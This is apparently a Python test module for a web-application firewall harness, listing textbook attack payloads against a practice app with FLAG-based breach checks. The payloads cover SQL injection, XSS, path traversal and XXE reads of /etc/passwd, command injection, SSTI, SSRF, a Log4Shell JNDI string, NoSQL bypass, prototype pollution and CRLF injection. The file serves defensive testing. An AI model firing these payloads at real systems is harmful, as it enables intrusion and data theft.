"""Fixed, publicly documented test vectors -- the canonical textbook example
for each attack class, one or two per category. These are the same kind of
strings shipped in WAF test suites (OWASP CRS regression tests, etc.).

Each vector names the practice-app endpoint it targets and a `breach` function
that recognises proof the UNPROTECTED app was exploited (a FLAG token, an
evaluated template result, etc.). The harness only counts a gap when the
oracle confirms a breach AND the shield let it through.
"""
import re

FLAG_RE = re.compile(r"FLAG\{[a-z0-9-]+-[0-9a-f]{8}\}")


def _flag(resp):
    return bool(FLAG_RE.search(resp.text))


# Each vector: category, name, how to place it in a request (method/path/param
# or body), the payload, and the breach oracle.
VECTORS = [
    # SQL injection -> /search?q=
    dict(category="sqli", name="boolean-or", method="GET", path="/search", param="q",
         payload="' OR 1=1--", breach=_flag),
    dict(category="sqli", name="union-select", method="GET", path="/search", param="q",
         payload="' UNION SELECT flag FROM secrets--", breach=_flag),

    # Reflected XSS -> /greet?name=  (breach = payload reflected unescaped)
    dict(category="xss", name="script-tag", method="GET", path="/greet", param="name",
         payload="<script>alert(1)</script>",
         breach=lambda r: "<script>alert(1)</script>" in r.text),
    dict(category="xss", name="svg-onload", method="GET", path="/greet", param="name",
         payload="<svg onload=alert(1)>",
         breach=lambda r: "<svg onload=alert(1)>" in r.text),

    # Path traversal -> /file?name=
    dict(category="traversal", name="dotdot-secret", method="GET", path="/file", param="name",
         payload="../secret.txt", breach=_flag),
    dict(category="traversal", name="etc-passwd", method="GET", path="/file", param="name",
         payload="../../../../etc/passwd",
         breach=lambda r: "root:" in r.text or _flag(r)),

    # OS command injection -> /ping?host=
    dict(category="cmdi", name="semicolon-id", method="GET", path="/ping", param="host",
         payload="127.0.0.1; id", breach=_flag),
    dict(category="cmdi", name="pipe-cat-flag", method="GET", path="/ping", param="host",
         payload="127.0.0.1 | cat flag", breach=_flag),

    # Server-side template injection -> /render?tpl=
    dict(category="ssti", name="arith", method="GET", path="/render", param="tpl",
         payload="{{1337*7331}}", breach=lambda r: "9801547" in r.text),
    dict(category="ssti", name="config-leak", method="GET", path="/render", param="tpl",
         payload="{{config}}", breach=_flag),

    # SSRF -> /fetch?url=
    dict(category="ssrf", name="loopback", method="GET", path="/fetch", param="url",
         payload="http://127.0.0.1/admin", breach=_flag),
    dict(category="ssrf", name="file-scheme", method="GET", path="/fetch", param="url",
         payload="file:///etc/passwd", breach=_flag),

    # Log4Shell-style lookup -> /log (User-Agent header)
    dict(category="log4j", name="jndi-ua", method="GET", path="/log", param=None,
         header=("User-Agent", "${jndi:ldap://x/a}"), payload="${jndi:ldap://x/a}", breach=_flag),

    # XXE -> POST /xml
    dict(category="xxe", name="external-entity", method="POST", path="/xml",
         content_type="application/xml",
         payload='<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>',
         breach=_flag),

    # NoSQL auth bypass -> POST /login
    dict(category="nosql", name="ne-operator", method="POST", path="/login",
         content_type="application/json",
         payload='{"user":{"$ne":null},"pass":{"$ne":null}}', breach=_flag),

    # Prototype pollution -> POST /profile
    dict(category="proto", name="proto-isadmin", method="POST", path="/profile",
         content_type="application/json",
         payload='{"__proto__":{"isAdmin":true}}', breach=_flag),

    # CRLF / header injection -> /redirect?to=
    dict(category="crlf", name="header-inject", method="GET", path="/redirect", param="to",
         payload="/\r\nSet-Cookie: x=1", breach=_flag),
]


def all_vectors():
    return VECTORS


def proves_breach(vec, resp):
    try:
        return vec["breach"](resp)
    except Exception:
        return False
